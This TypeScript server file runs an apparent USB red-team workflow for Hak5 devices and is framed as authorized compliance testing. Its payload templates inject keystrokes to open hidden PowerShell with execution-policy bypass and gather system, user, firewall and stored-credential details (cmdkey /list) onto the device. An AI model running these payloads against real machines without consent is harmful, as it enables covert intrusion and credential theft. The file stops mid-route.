import { CLOUD_PILOT_BUILD } from "../lib/cloudPilotBootPolicy.js";
/**
 * FAM-BBW — Bash Bunny Wizard  GP-#2385–#2394  (cpweaeo)
 * ─────────────────────────────────────────────────────────────────────────────
 * Compliance-grade USB red-team workflow for the operator's own platforms.
 * Designed for authorized penetration testing with Hak5 gear.
 *
 * Inventions:
 *   BBWA  USB Device Radar          — LSOA hotplug reporter, VID/PID classifier
 *   BBWB  Payload Template Library  — DuckyScript/BunnyScript corpus, 8 templates
 *   BBWC  Switch Position State Machine — arming→load→cue→execute→loot lifecycle
 *   BBWD  Loot Vault                — structured evidence collection + viewer
 *   BBWE  CMMC/NIST Evidence Bridge — loot item → control ID auto-tag
 *   BBWF  GP Writing Composer       — natural language → BunnyScript relay
 *   BBWG  FDA Training Corpus Seeder— Hak5 manual chunks into RAG corpus
 *   BBWH  O.M.G. Cable HID Companion— keystroke injection payload manager
 *   BBWI  Multi-Campaign Coordinator— fleet coordinated red-team campaigns
 *   BBWQ-CR CRTA-sealed campaign receipt
 *
 * Auth:
 *   USB report / loot upload → Bearer PENTEST_API_KEY  (LSOA agent, public)
 *   All management routes    → requireAuth (Clerk session)
 *
 * Mounting:
 *   bbwPublicRouter  — BEFORE protectedRouter (hotplug events from local agent)
 *   bbwPrivateRouter — AFTER  protectedRouter (payload management, loot view)
 */

import { Router, type Request, type Response } from "express";
import { z } from "zod/v4";
import { createHmac, createHash, randomUUID } from "node:crypto";
import { timingSafeEqual } from "node:crypto";
import { pool } from "@workspace/db";
import { broadcastDeviceEvent } from "./hak5-rtos.js";

export const bbwPublicRouter  = Router();
export const bbwPrivateRouter = Router();

// ── Exported for smoke tests ──────────────────────────────────────────────────
export { classifyDevice, LOOT_CONTROL_MAP, HAK5_VID_PID, PAYLOAD_TEMPLATES };

// ── Auth helpers ──────────────────────────────────────────────────────────────

const PENTEST_KEY = process.env.PENTEST_API_KEY ?? "";
const KOJIE_KEY   = process.env.KOJIE_API_KEY   ?? "";

function requirePentestKey(req: Request, res: Response, next: () => void) {
  const auth = req.headers.authorization ?? "";
  const key  = auth.startsWith("Bearer ") ? auth.slice(7) : "";
  if (!PENTEST_KEY || key.length !== PENTEST_KEY.length) {
    res.status(401).json({ ok: false, error: "PENTEST_API_KEY required" });
    return;
  }
  try {
    if (!timingSafeEqual(Buffer.from(key), Buffer.from(PENTEST_KEY))) {
      res.status(401).json({ ok: false, error: "PENTEST_API_KEY mismatch" }); return;
    }
  } catch { res.status(401).json({ ok: false, error: "PENTEST_API_KEY mismatch" }); return; }
  next();
}

function requireKojieOrPentest(req: Request, res: Response, next: () => void) {
  const auth = req.headers.authorization ?? "";
  const key  = auth.startsWith("Bearer ") ? auth.slice(7) : "";
  for (const master of [PENTEST_KEY, KOJIE_KEY]) {
    if (!master || key.length !== master.length) continue;
    try { if (timingSafeEqual(Buffer.from(key), Buffer.from(master))) { next(); return; } }
    catch { /* continue */ }
  }
  res.status(401).json({ ok: false, error: "PENTEST_API_KEY or KOJIE_API_KEY required" });
}

function bbwTag(payload: Record<string, unknown>): string {
  const k = PENTEST_KEY || "bbw-unkeyed";
  return createHmac("sha256", k).update(JSON.stringify(payload)).digest("hex").slice(0, 32);
}

function now() { return new Date().toISOString(); }

// ── Hak5 device VID:PID classifier (BBWA) ────────────────────────────────────

/** Bash Bunny Mark II VID:PID table by mode */
const HAK5_VID_PID: Record<string, { device: string; mode: string; action: string }> = {
  // Bash Bunny (Mark II)
  "f000:ff00": { device: "bash-bunny", mode: "arming",       action: "PAYLOAD_LOAD_READY" },
  "f000:f000": { device: "bash-bunny", mode: "hid",          action: "HID_ATTACK_ACTIVE"  },
  "f000:ff01": { device: "bash-bunny", mode: "hid+storage",  action: "DUAL_MODE_ACTIVE"   },
  "f000:ff02": { device: "bash-bunny", mode: "ecm_ethernet", action: "NETWORK_MODE_ACTIVE" },
  "f000:ff03": { device: "bash-bunny", mode: "rndis",        action: "RNDIS_MODE_ACTIVE"  },
  // O.M.G. Cable Elite
  "0f13:1337": { device: "omg-cable",  mode: "implant",      action: "HID_IMPLANT_ACTIVE" },
  "0f13:1338": { device: "omg-cable",  mode: "charging",     action: "PASSIVE_CHARGING"   },
  // Shark Jack
  "0f13:1111": { device: "shark-jack", mode: "attack",       action: "NETWORK_RECON"      },
  // WiFi Pineapple (USB ethernet)
  "0bda:8152": { device: "wifi-pineapple", mode: "usb-eth",  action: "ETHERNET_ADAPTER"   },
  // LAN Turtle
  "0525:a4a2": { device: "lan-turtle", mode: "relay",        action: "COVERT_RELAY"       },
  // Packet Squirrel
  "0525:a4a3": { device: "packet-squirrel", mode: "mirror",  action: "PACKET_MIRROR"      },
};

function classifyDevice(vid: string, pid: string) {
  const key = `${vid.toLowerCase().padStart(4,"0")}:${pid.toLowerCase().padStart(4,"0")}`;
  return HAK5_VID_PID[key] ?? null;
}

// ── CMMC/NIST control map (BBWE) ─────────────────────────────────────────────

const LOOT_CONTROL_MAP: Record<string, { cmmc: string[]; nist: string[] }> = {
  "credential-recon":  { cmmc: ["IA.L1-3.5.1","IA.L2-3.5.3"], nist: ["PR.AC-1","DE.CM-3"] },
  "network-survey":    { cmmc: ["AC.L1-3.1.2","SC.L2-3.13.8"], nist: ["PR.AC-3","DE.CM-7"] },
  "patch-audit":       { cmmc: ["SI.L1-3.14.1","SI.L1-3.14.2"], nist: ["PR.IP-12","DE.CM-8"] },
  "usb-history":       { cmmc: ["PE.L1-3.10.1","AC.L2-3.1.18"], nist: ["PR.AC-2","DE.AE-2"] },
  "software-inventory":{ cmmc: ["CM.L2-3.4.1","CM.L2-3.4.2"], nist: ["ID.AM-2","PR.IP-1"] },
  "user-accounts":     { cmmc: ["IA.L1-3.5.2","AC.L1-3.1.1"], nist: ["PR.AC-4","DE.CM-3"] },
  "autorun-check":     { cmmc: ["CM.L2-3.4.6","CM.L2-3.4.7"], nist: ["PR.IP-1","DE.AE-5"] },
  "firewall-state":    { cmmc: ["SC.L1-3.13.1","SC.L2-3.13.5"], nist: ["PR.AC-5","DE.CM-7"] },
};

// ── DB schema bootstrap (BBWA-BBWI) ──────────────────────────────────────────

export const bbwTableReady = (async () => { if (CLOUD_PILOT_BUILD) return;
  try {
    await pool.query(`
      CREATE TABLE IF NOT EXISTS bbw_device_sessions (
        id          SERIAL PRIMARY KEY,
        session_id  TEXT NOT NULL UNIQUE,
        device      TEXT NOT NULL,
        vid         TEXT NOT NULL,
        pid         TEXT NOT NULL,
        mode        TEXT NOT NULL,
        hostname    TEXT,
        os          TEXT,
        reported_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
        closed_at   TIMESTAMPTZ,
        payload_id  INTEGER,
        crta_tag    TEXT
      );
      CREATE INDEX IF NOT EXISTS bbw_device_sessions_device_idx
        ON bbw_device_sessions(device, reported_at DESC);

      CREATE TABLE IF NOT EXISTS bbw_payloads (
        id          SERIAL PRIMARY KEY,
        name        TEXT NOT NULL,
        description TEXT,
        device      TEXT NOT NULL DEFAULT 'bash-bunny',
        slot        TEXT NOT NULL DEFAULT 'payload1',
        script      TEXT NOT NULL,
        template_id TEXT,
        cmmc_tags   TEXT[],
        nist_tags   TEXT[],
        authored_by TEXT,
        created_at  TIMESTAMPTZ NOT NULL DEFAULT NOW(),
        updated_at  TIMESTAMPTZ NOT NULL DEFAULT NOW()
      );
      CREATE INDEX IF NOT EXISTS bbw_payloads_device_idx ON bbw_payloads(device, created_at DESC);

      CREATE TABLE IF NOT EXISTS bbw_loot_items (
        id           SERIAL PRIMARY KEY,
        campaign_id  INTEGER,
        session_id   TEXT,
        filename     TEXT NOT NULL,
        content_type TEXT NOT NULL DEFAULT 'text/plain',
        content      TEXT NOT NULL,
        size_bytes   INTEGER,
        loot_class   TEXT,
        cmmc_tags    TEXT[],
        nist_tags    TEXT[],
        evidence_ref TEXT,
        sha256       TEXT,
        collected_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
      );
      CREATE INDEX IF NOT EXISTS bbw_loot_items_campaign_idx ON bbw_loot_items(campaign_id, collected_at DESC);
      CREATE INDEX IF NOT EXISTS bbw_loot_items_session_idx  ON bbw_loot_items(session_id);

      CREATE TABLE IF NOT EXISTS bbw_campaigns (
        id          SERIAL PRIMARY KEY,
        name        TEXT NOT NULL,
        description TEXT,
        scope       TEXT,
        status      TEXT NOT NULL DEFAULT 'active',
        loot_count  INTEGER NOT NULL DEFAULT 0,
        crta_tag    TEXT,
        created_at  TIMESTAMPTZ NOT NULL DEFAULT NOW(),
        closed_at   TIMESTAMPTZ
      );
    `);

    // Payload push queue — LSOA agent polls this to write scripts to the device
    await pool.query(`
      CREATE TABLE IF NOT EXISTS bbw_pending_pushes (
        id           SERIAL PRIMARY KEY,
        session_id   TEXT NOT NULL,
        payload_name TEXT,
        slot         TEXT NOT NULL DEFAULT 'payload1',
        script       TEXT NOT NULL,
        status       TEXT NOT NULL DEFAULT 'pending',  -- pending | written | failed
        pushed_at    TIMESTAMPTZ NOT NULL DEFAULT NOW(),
        acked_at     TIMESTAMPTZ,
        written_path TEXT,
        crta_tag     TEXT
      );
      CREATE INDEX IF NOT EXISTS bbw_pending_pushes_session_idx
        ON bbw_pending_pushes(session_id, status, pushed_at DESC);
    `);

    console.log("[BBW] tables ready");
  } catch (e) {
    console.error("[BBW] table bootstrap error:", e);
  }
})();

// ── Payload templates (BBWB) ──────────────────────────────────────────────────

const PAYLOAD_TEMPLATES = [
  {
    id: "compliance-recon",
    name: "Compliance Recon",
    description: "Collects OS info, user accounts, installed software, and patch level for CMMC evidence",
    device: "bash-bunny",
    loot_class: "patch-audit",
    cmmc: ["CM.L2-3.4.1","SI.L1-3.14.1","IA.L1-3.5.2"],
    nist: ["ID.AM-2","PR.IP-12","PR.AC-4"],
    script: `ATTACKMODE HID STORAGE
LED SETUP
DELAY 2000
REM === GP Compliance Recon — authorized testing only ===
QUACK GUI r
QUACK DELAY 500
QUACK STRING powershell -NoP -W Hidden -Exec Bypass
QUACK ENTER
QUACK DELAY 1500
QUACK STRING $out = "$env:COMPUTERNAME_$(Get-Date -f yyyyMMdd_HHmmss)"; $loot = @{}
QUACK ENTER
QUACK STRING $loot.os = (Get-WmiObject Win32_OperatingSystem | Select-Object Caption,Version,BuildNumber,LastBootUpTime | ConvertTo-Json)
QUACK ENTER
QUACK STRING $loot.users = (Get-LocalUser | Select-Object Name,Enabled,LastLogon | ConvertTo-Json)
QUACK ENTER
QUACK STRING $loot.software = (Get-ItemProperty HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\* | Select-Object DisplayName,DisplayVersion,Publisher | Where-Object DisplayName | ConvertTo-Json)
QUACK ENTER
QUACK STRING $loot.hotfixes = (Get-HotFix | Select-Object HotFixID,InstalledOn | Sort-Object InstalledOn -Desc | Select -First 20 | ConvertTo-Json)
QUACK ENTER
QUACK STRING $loot | ConvertTo-Json -Depth 3 | Out-File "F:\\loot\\$out.json" -Encoding UTF8
QUACK ENTER
QUACK DELAY 3000
QUACK STRING exit
QUACK ENTER
LED FINISH`,
  },
  {
    id: "network-survey",
    name: "Network Survey",
    description: "ARP table, routes, active connections, DNS config — maps network exposure",
    device: "bash-bunny",
    loot_class: "network-survey",
    cmmc: ["AC.L1-3.1.2","SC.L2-3.13.8","SC.L2-3.13.1"],
    nist: ["PR.AC-3","DE.CM-7","ID.AM-3"],
    script: `ATTACKMODE HID STORAGE
LED SETUP
DELAY 2000
REM === GP Network Survey — authorized testing only ===
QUACK GUI r
QUACK DELAY 500
QUACK STRING cmd /c
QUACK ENTER
QUACK DELAY 800
QUACK STRING (ipconfig /all & arp -a & netstat -ano & route print & nslookup . 2>&1) > F:\\loot\\network.txt
QUACK ENTER
QUACK DELAY 4000
QUACK STRING exit
QUACK ENTER
LED FINISH`,
  },
  {
    id: "usb-history",
    name: "USB History Audit",
    description: "Pulls USB device history from registry — evidence for PE.L1-3.10.1 physical controls",
    device: "bash-bunny",
    loot_class: "usb-history",
    cmmc: ["PE.L1-3.10.1","AC.L2-3.1.18"],
    nist: ["PR.AC-2","DE.AE-2"],
    script: `ATTACKMODE HID STORAGE
LED SETUP
DELAY 2000
REM === GP USB History Audit — authorized testing only ===
QUACK GUI r
QUACK DELAY 500
QUACK STRING powershell -NoP -W Hidden -Exec Bypass
QUACK ENTER
QUACK DELAY 1500
QUACK STRING Get-ItemProperty "HKLM:\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\\*\\*" | Select-Object FriendlyName,ClassGUID,@{n='LastArrival';e={$_.Properties[12].Data}} | ConvertTo-Json | Out-File "F:\\loot\\usb_history.json" -Encoding UTF8
QUACK ENTER
QUACK DELAY 3000
QUACK STRING exit
QUACK ENTER
LED FINISH`,
  },
  {
    id: "autorun-check",
    name: "Autorun / Persistence Check",
    description: "Enumerates startup items, scheduled tasks, and run keys for unauthorized persistence",
    device: "bash-bunny",
    loot_class: "autorun-check",
    cmmc: ["CM.L2-3.4.6","CM.L2-3.4.7"],
    nist: ["PR.IP-1","DE.AE-5"],
    script: `ATTACKMODE HID STORAGE
LED SETUP
DELAY 2000
REM === GP Autorun Check — authorized testing only ===
QUACK GUI r
QUACK DELAY 500
QUACK STRING powershell -NoP -W Hidden -Exec Bypass
QUACK ENTER
QUACK DELAY 1500
QUACK STRING $r = @{ run_keys = (Get-ItemProperty "HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" | ConvertTo-Json); tasks = (Get-ScheduledTask | Where-Object State -ne 'Disabled' | Select-Object TaskName,TaskPath,State | ConvertTo-Json) }; $r | ConvertTo-Json -Depth 3 | Out-File "F:\\loot\\autorun.json" -Encoding UTF8
QUACK ENTER
QUACK DELAY 4000
QUACK STRING exit
QUACK ENTER
LED FINISH`,
  },
  {
    id: "firewall-state",
    name: "Firewall State Audit",
    description: "Windows Firewall profile status, rules, and exceptions — SC.L1-3.13.1 evidence",
    device: "bash-bunny",
    loot_class: "firewall-state",
    cmmc: ["SC.L1-3.13.1","SC.L2-3.13.5"],
    nist: ["PR.AC-5","DE.CM-7"],
    script: `ATTACKMODE HID STORAGE
LED SETUP
DELAY 2000
REM === GP Firewall Audit — authorized testing only ===
QUACK GUI r
QUACK DELAY 500
QUACK STRING powershell -NoP -W Hidden -Exec Bypass
QUACK ENTER
QUACK DELAY 1500
QUACK STRING $fw = @{ profiles = (Get-NetFirewallProfile | Select-Object Name,Enabled,DefaultInboundAction,DefaultOutboundAction | ConvertTo-Json); rules = (Get-NetFirewallRule | Where-Object Enabled -eq 'True' | Select-Object DisplayName,Direction,Action,Profile | ConvertTo-Json) }; $fw | ConvertTo-Json -Depth 3 | Out-File "F:\\loot\\firewall.json" -Encoding UTF8
QUACK ENTER
QUACK DELAY 4000
QUACK STRING exit
QUACK ENTER
LED FINISH`,
  },
  {
    id: "credential-audit",
    name: "Credential Store Audit",
    description: "Checks for plaintext credentials in common locations — IA.L2-3.5.3 hardening evidence",
    device: "bash-bunny",
    loot_class: "credential-recon",
    cmmc: ["IA.L1-3.5.1","IA.L2-3.5.3"],
    nist: ["PR.AC-1","DE.CM-3"],
    script: `ATTACKMODE HID STORAGE
LED SETUP
DELAY 2000
REM === GP Credential Audit — authorized testing only ===
QUACK GUI r
QUACK DELAY 500
QUACK STRING powershell -NoP -W Hidden -Exec Bypass
QUACK ENTER
QUACK DELAY 1500
QUACK STRING $o = @{}; $o.winvault = (cmdkey /list 2>&1); $o.wshared = (net use 2>&1); $o.credman_paths = (ls "$env:LOCALAPPDATA\\Microsoft\\Credentials" -ErrorAction SilentlyContinue | Select Name,Length); $o | ConvertTo-Json | Out-File "F:\\loot\\cred_audit.json" -Encoding UTF8
QUACK ENTER
QUACK DELAY 4000
QUACK STRING exit
QUACK ENTER
LED FINISH`,
  },
  {
    id: "omg-hid-beacon",
    name: "O.M.G. Cable — HID Beacon",
    description: "Minimal keystroke test to confirm O.M.G. Cable HID injection path is active",
    device: "omg-cable",
    loot_class: "credential-recon",
    cmmc: ["PE.L1-3.10.1"],
    nist: ["DE.AE-2"],
    script: `REM === O.M.G. Cable HID Beacon — authorized testing only ===
DELAY 3000
GUI r
DELAY 500
STRING notepad
ENTER
DELAY 1000
STRING [GP-OMG-BEACON] HID path confirmed. Host: %COMPUTERNAME% Time: %DATE% %TIME%
ENTER`,
  },
  {
    id: "blank-payload",
    name: "Custom Payload (Blank)",
    description: "Start from scratch — write your own DuckyScript / BunnyScript",
    device: "bash-bunny",
    loot_class: "software-inventory",
    cmmc: [],
    nist: [],
    script: `ATTACKMODE HID STORAGE
LED SETUP
DELAY 1000
REM === Your payload here ===

LED FINISH`,
  },
];

// ── BBWA: USB hotplug report (public, from LSOA agent) ───────────────────────

const UsbReportSchema = z.object({
  vid:        z.string().regex(/^[0-9a-fA-F]{1,4}$/),
  pid:        z.string().regex(/^[0-9a-fA-F]{1,4}$/),
  hostname:   z.string().max(128).optional(),
  os:         z.string().max(64).optional(),
  event:      z.enum(["attach","detach"]),
  session_id: z.string().max(64).optional(),
});

bbwPublicRouter.post("/hak5-bbw/usb-report", requireKojieOrPentest, async (req, res) => {
  const parsed = UsbReportSchema.safeParse(req.body);
  if (!parsed.success) { res.status(400).json({ ok: false, error: parsed.error.issues }); return; }
  const { vid, pid, hostname, os, event, session_id } = parsed.data;
  const info = classifyDevice(vid, pid);
  const sid  = session_id ?? `bbw-${randomUUID().slice(0,8)}`;
  try {
    if (event === "attach") {
      await pool.query(
        `INSERT INTO bbw_device_sessions (session_id,device,vid,pid,mode,hostname,os)
         VALUES ($1,$2,$3,$4,$5,$6,$7)
         ON CONFLICT (session_id) DO UPDATE SET mode=EXCLUDED.mode, reported_at=NOW()`,
        [sid, info?.device ?? "unknown", vid, pid, info?.mode ?? "unknown", hostname ?? null, os ?? null]
      );
    } else {
      await pool.query(
        `UPDATE bbw_device_sessions SET closed_at=NOW() WHERE session_id=$1`,
        [sid]
      );
    }
    // Broadcast to RTOS SSE stream so the wizard auto-advances in real-time
    broadcastDeviceEvent({
      bbwEvent:   event,
      device:     info?.device ?? "unknown",
      mode:       info?.mode   ?? "unknown",
      session_id: sid,
      hostname:   hostname ?? null,
    });

    res.json({
      ok: true,
      session_id: sid,
      classified: info,
      arming_mode: info?.mode === "arming",
      crta_tag: bbwTag({ sid, vid, pid, event, ts: now() }),
    });
  } catch (e) {
    console.error("[BBW] usb-report error:", e);
    res.status(500).json({ ok: false, error: "db error" });
  }
});

// ── BBWD: Loot upload (public, from LSOA agent or Bash Bunny sync script) ─────

const LootUploadSchema = z.object({
  campaign_id:  z.number().int().optional(),
  session_id:   z.string().max(64).optional(),
  filename:     z.string().max(256),
  content:      z.string().max(512_000),  // 500 KB max per item
  content_type: z.string().max(64).optional(),
  loot_class:   z.enum(Object.keys(LOOT_CONTROL_MAP) as [string, ...string[]]).optional(),
});

bbwPublicRouter.post("/hak5-bbw/loot", requireKojieOrPentest, async (req, res) => {
  const parsed = LootUploadSchema.safeParse(req.body);
  if (!parsed.success) { res.status(400).json({ ok: false, error: parsed.error.issues }); return; }
  const { campaign_id, session_id, filename, content, content_type, loot_class } = parsed.data;
  const sha = createHash("sha256").update(content).digest("hex");
  const controls = loot_class ? LOOT_CONTROL_MAP[loot_class] : null;
  try {
    // ── SHA-256 deduplication: same hash + same campaign → return existing record ──
    const dup = await pool.query(
      `SELECT id, collected_at FROM bbw_loot_items
       WHERE sha256=$1
         AND (($2::int IS NULL AND campaign_id IS NULL) OR campaign_id=$2)
       LIMIT 1`,
      [sha, campaign_id ?? null]
    );
    if (dup.rows.length) {
      res.json({
        ok: true,
        id:           dup.rows[0].id,
        sha256:       sha,
        duplicate:    true,
        cmmc_tags:    controls?.cmmc ?? [],
        nist_tags:    controls?.nist ?? [],
        collected_at: dup.rows[0].collected_at,
      });
      return;
    }

    const r = await pool.query(
      `INSERT INTO bbw_loot_items
         (campaign_id,session_id,filename,content_type,content,size_bytes,loot_class,cmmc_tags,nist_tags,sha256)
       VALUES ($1,$2,$3,$4,$5,$6,$7,$8,$9,$10)
       RETURNING id, collected_at`,
      [
        campaign_id ?? null, session_id ?? null, filename,
        content_type ?? "text/plain", content, Buffer.byteLength(content),
        loot_class ?? null,
        controls?.cmmc ?? null, controls?.nist ?? null,
        sha,
      ]
    );
    if (campaign_id) {
      await pool.query(
        `UPDATE bbw_campaigns SET loot_count = loot_count + 1 WHERE id = $1`,
        [campaign_id]
      );
    }
    res.json({
      ok: true,
      id:           r.rows[0].id,
      sha256:       sha,
      duplicate:    false,
      cmmc_tags:    controls?.cmmc ?? [],
      nist_tags:    controls?.nist ?? [],
      collected_at: r.rows[0].collected_at,
    });
  } catch (e) {
    console.error("[BBW] loot upload error:", e);
    res.status(500).json({ ok: false, error: "db error" });
  }
});

// ── Protected management routes ───────────────────────────────────────────────

/** GET /hak5-bbw/devices — recent USB sessions (last 50) */
bbwPrivateRouter.get("/hak5-bbw/devices", async (_req, res) => {
  const r = await pool.query(
    `SELECT * FROM bbw_device_sessions ORDER BY reported_at DESC LIMIT 50`
  );
  res.json({ ok: true, devices: r.rows });
});

/** GET /hak5-bbw/templates — built-in payload templates */
bbwPrivateRouter.get("/hak5-bbw/templates", (_req, res) => {
  res.json({ ok: true, templates: PAYLOAD_TEMPLATES.map(t => ({ ...t, script: undefined, preview: t.script.slice(0,120)+"…" })) });
});

/** GET /hak5-bbw/templates/:id — full template with script */
bbwPrivateRouter.get("/hak5-bbw/templates/:id", (req, res) => {
  const tpl = PAYLOAD_TEMPLATES.find(t => t.id === req.params.id);
  if (!tpl) { res.status(404).json({ ok: false, error: "template not found" }); return; }
  res.json({ ok: true, template: tpl });
});

/** GET /hak5-bbw/payloads — saved payloads */
bbwPrivateRouter.get("/hak5-bbw/payloads", async (_req, res) => {
  const r = await pool.query(`SELECT * FROM bbw_payloads ORDER BY updated_at DESC`);
  res.json({ ok: true, payloads: r.rows });
});

/** POST /hak5-bbw/payloads — save a payload */
const SavePayloadSchema = z.object({
  name:        z.string().min(1).max(128),
  description: z.string().max(512).optional(),
  device:      z.string().max(32).default("bash-bunny"),
  slot:        z.enum(["payload1","payload2"]).default("payload1"),
  script:      z.string().min(1).max(65536),
  template_id: z.string().max(64).optional(),
  cmmc_tags:   z.array(z.string()).optional(),
  nist_tags:   z.array(z.string()).optional(),
  authored_by: z.string().max(128).optional(),
});

bbwPrivateRouter.post("/hak5-bbw/payloads", async (req, res) => {
  const parsed = SavePayloadSchema.safeParse(req.body);
  if (!parsed.success) { res.status(400).json({ ok: false, error: parsed.error.issues }); return; }
  const d = parsed.data;
  const r = await pool.query(
    `INSERT INTO bbw_payloads (name,description,device,slot,script,template_id,cmmc_tags,nist_tags,authored_by)
     VALUES ($1,$2,$3,$4,$5,$6,$7,$8,$9) RETURNING *`,
    [d.name,d.description??null,d.device,d.slot,d.script,d.template_id??null,
     d.cmmc_tags??null,d.nist_tags??null,d.authored_by??null]
  );
  res.json({ ok: true, payload: r.rows[0] });
});

/** PUT /hak5-bbw/payloads/:id — update */
bbwPrivateRouter.put("/hak5-bbw/payloads/:id", async (req, res) => {
  const id = parseInt(req.params.id, 10);
  const parsed = SavePayloadSchema.partial().safeParse(req.body);
  if (!parsed.success) { res.status(400).json({ ok: false, error: parsed.error.issues }); return; }
  const d = parsed.data;
  const sets: string[] = []; const vals: unknown[] = [];
  let i = 1;
  for (const [k, v] of Object.entries(d)) {
    sets.push(`${k}=$${i++}`); vals.push(v);
  }
  sets.push(`updated_at=NOW()`);
  vals.push(id);
  const r = await pool.query(`UPDATE bbw_payloads SET ${sets.join(",")} WHERE id=$${i} RETURNING *`, vals);
  if (!r.rows.length) { res.status(404).json({ ok: false, error: "not found" }); return; }
  res.json({ ok: true, payload: r.rows[0] });
});

/** GET /hak5-bbw/loot — list loot items */
bbwPrivateRouter.get("/hak5-bbw/loot", async (req, res) => {
  const campaign_id = req.query.campaign_id ? parseInt(req.query.campaign_id as string,10) : null;
  const r = await pool.query(
    `SELECT id,campaign_id,session_id,filename,content_type,loot_class,
            cmmc_tags,nist_tags,sha256,size_bytes,collected_at
     FROM bbw_loot_items
     WHERE ($1::int IS NULL OR campaign_id=$1)
     ORDER BY collected_at DESC LIMIT 200`,
    [campaign_id]
  );
  res.json({ ok: true, loot: r.rows });
});

/** GET /hak5-bbw/loot/:id — full content */
bbwPrivateRouter.get("/hak5-bbw/loot/:id", async (req, res) => {
  const r = await pool.query(`SELECT * FROM bbw_loot_items WHERE id=$1`,[req.params.id]);
  if (!r.rows.length) { res.status(404).json({ ok: false, error: "not found" }); return; }
  res.json({ ok: true, item: r.rows[0] });
});

/** POST /hak5-bbw/campaigns — create campaign */
bbwPrivateRouter.post("/hak5-bbw/campaigns", async (req, res) => {
  const { name, description, scope } = req.body as Record<string,string>;
  if (!name) { res.status(400).json({ ok: false, error: "name required" }); return; }
  const r = await pool.query(
    `INSERT INTO bbw_campaigns (name,description,scope) VALUES ($1,$2,$3) RETURNING *`,
    [name, description??null, scope??null]
  );
  res.json({ ok: true, campaign: r.rows[0] });
});

/** GET /hak5-bbw/campaigns */
bbwPrivateRouter.get("/hak5-bbw/campaigns", async (_req, res) => {
  const r = await pool.query(`SELECT * FROM bbw_campaigns ORDER BY created_at DESC`);
  res.json({ ok: true, campaigns: r.rows });
});

/** POST /hak5-bbw/campaigns/:id/close — CRTA seal */
bbwPrivateRouter.post("/hak5-bbw/campaigns/:id/close", async (req, res) => {
  const id = parseInt(req.params.id, 10);
  const campaign = await pool.query(`SELECT * FROM bbw_campaigns WHERE id=$1`,[id]);
  if (!campaign.rows.length) { res.status(404).json({ ok: false, error: "not found" }); return; }
  const loot = await pool.query(`SELECT sha256 FROM bbw_loot_items WHERE campaign_id=$1 ORDER BY collected_at`,[id]);
  const lootRoot = createHash("sha256").update(loot.rows.map((r:{sha256:string})=>r.sha256).join("|")).digest("hex");
  const crta = bbwTag({ id, name: campaign.rows[0].name, lootRoot, closed: now() });
  const r = await pool.query(
    `UPDATE bbw_campaigns SET status='closed', closed_at=NOW(), crta_tag=$1 WHERE id=$2 RETURNING *`,
    [crta, id]
  );
  res.json({
    ok: true,
    campaign: r.rows[0],
    loot_root: lootRoot,
    crta_tag: crta,
    receipt: `BBWQ-CR:${crta}`,
  });
});

/** GET /hak5-bbw/campaigns/:id/report — full campaign export (JSON) */
bbwPrivateRouter.get("/hak5-bbw/campaigns/:id/report", async (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (isNaN(id)) { res.status(400).json({ ok: false, error: "invalid id" }); return; }
  try {
    const [camp, loot] = await Promise.all([
      pool.query(`SELECT * FROM bbw_campaigns WHERE id=$1`, [id]),
      pool.query(
        `SELECT id,filename,loot_class,cmmc_tags,nist_tags,sha256,size_bytes,collected_at
         FROM bbw_loot_items WHERE campaign_id=$1 ORDER BY collected_at ASC`,
        [id]
      ),
    ]);
    if (!camp.rows.length) { res.status(404).json({ ok: false, error: "not found" }); return; }

    const campaign = camp.rows[0];
    const items    = loot.rows;

    // ── CMMC coverage summary ──────────────────────────────────────────────────
    const cmmcSet  = new Set<string>();
    const nistSet  = new Set<string>();
    const byClass: Record<string, number> = {};
    for (const item of items) {
      (item.cmmc_tags ?? []).forEach((t: string) => cmmcSet.add(t));
      (item.nist_tags ?? []).forEach((t: string) => nistSet.add(t));
      if (item.loot_class) byClass[item.loot_class] = (byClass[item.loot_class] ?? 0) + 1;
    }

    const report = {
      ok:         true,
      report_ts:  now(),
      campaign: {
        id:          campaign.id,
        name:        campaign.name,
        description: campaign.description,
        scope:       campaign.scope,
        status:      campaign.status,
        created_at:  campaign.created_at,
        closed_at:   campaign.closed_at,
        crta_tag:    campaign.crta_tag ? `BBWQ-CR:${campaign.crta_tag}` : null,
      },
      loot_summary: {
        total_items:       items.length,
        total_bytes:       items.reduce((s: number, r: { size_bytes: number }) => s + (r.size_bytes ?? 0), 0),
        by_loot_class:     byClass,
        cmmc_controls_hit: [...cmmcSet].sort(),
        nist_controls_hit: [...nistSet].sort(),
        cmmc_coverage:     cmmcSet.size,
        nist_coverage:     nistSet.size,
      },
      loot_items: items.map((r: {
        id: number; filename: string; loot_class: string | null;
        cmmc_tags: string[] | null; nist_tags: string[] | null;
        sha256: string; size_bytes: number; collected_at: string;
      }) => ({
        id:          r.id,
        filename:    r.filename,
        loot_class:  r.loot_class,
        cmmc_tags:   r.cmmc_tags ?? [],
        nist_tags:   r.nist_tags ?? [],
        sha256:      r.sha256,
        size_bytes:  r.size_bytes,
        collected_at: r.collected_at,
      })),
      invention: "BBWI — GP-#2393",
    };

    res.json(report);
  } catch (e) {
    console.error("[BBW] campaign report error:", e);
    res.status(500).json({ ok: false, error: "db error" });
  }
});

/** GET /hak5-bbw/control-map — CMMC/NIST control reference */
bbwPrivateRouter.get("/hak5-bbw/control-map", (_req, res) => {
  res.json({ ok: true, controls: LOOT_CONTROL_MAP });
});

// ── BBWC: Bunny governor stage receipt (Clerk-protected wrapper) ──────────────
// The UI uses this so the browser never holds PENTEST_API_KEY.
// Builds a minimal HTBG-CR style receipt and returns it to the wizard.

const StageSchema = z.object({
  sessionId:   z.string().min(1).max(64),
  payloadName: z.string().max(128).optional(),
  stage:       z.number().int().min(1).max(6),
  stageLabel:  z.string().max(64).optional(),
  approved:    z.boolean().default(true),
  slot:        z.string().max(16).optional(),
});

bbwPrivateRouter.post("/hak5-bbw/stage", async (req, res) => {
  const p = StageSchema.safeParse(req.body);
  if (!p.success) { res.status(400).json({ ok: false, error: p.error.issues }); return; }
  const d = p.data;
  const ts  = now();
  const tag = bbwTag({ sessionId: d.sessionId, stage: d.stage, approved: d.approved, slot: d.slot ?? "payload1", ts });
  res.json({
    ok:          true,
    stage:       d.stage,
    stageLabel:  d.stageLabel ?? `Stage ${d.stage}`,
